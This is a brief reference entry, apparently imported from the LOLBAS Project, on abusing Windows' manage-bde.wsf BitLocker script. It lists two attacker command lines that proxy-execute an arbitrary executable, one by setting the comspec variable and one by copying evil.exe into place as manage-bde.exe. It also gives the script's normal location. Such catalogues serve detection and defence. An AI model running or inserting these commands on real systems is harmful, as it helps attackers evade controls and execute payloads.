---
title: "Manage-bde.wsf (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, execute]
---
# Manage-bde.wsf

Script for managing BitLocker

## How attackers use it
- **Execute** (T1216): Set the comspec variable to another executable prior to calling manage-bde.wsf for execution.
  `set comspec={PATH_ABSOLUTE:.exe} & cscript c:\windows\system32\manage-bde.wsf`
- **Execute** (T1216): Run the manage-bde.wsf script with a payload named manage-bde.exe in the same directory to run the payload file.
  `copy c:\users\person\evil.exe c:\users\public\manage-bde.exe & cd c:\users\public\ & cscript.exe c:\windows\system32\manage-bde.wsf`

## Normal locations
- `C:\Windows\System32\manage-bde.wsf`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
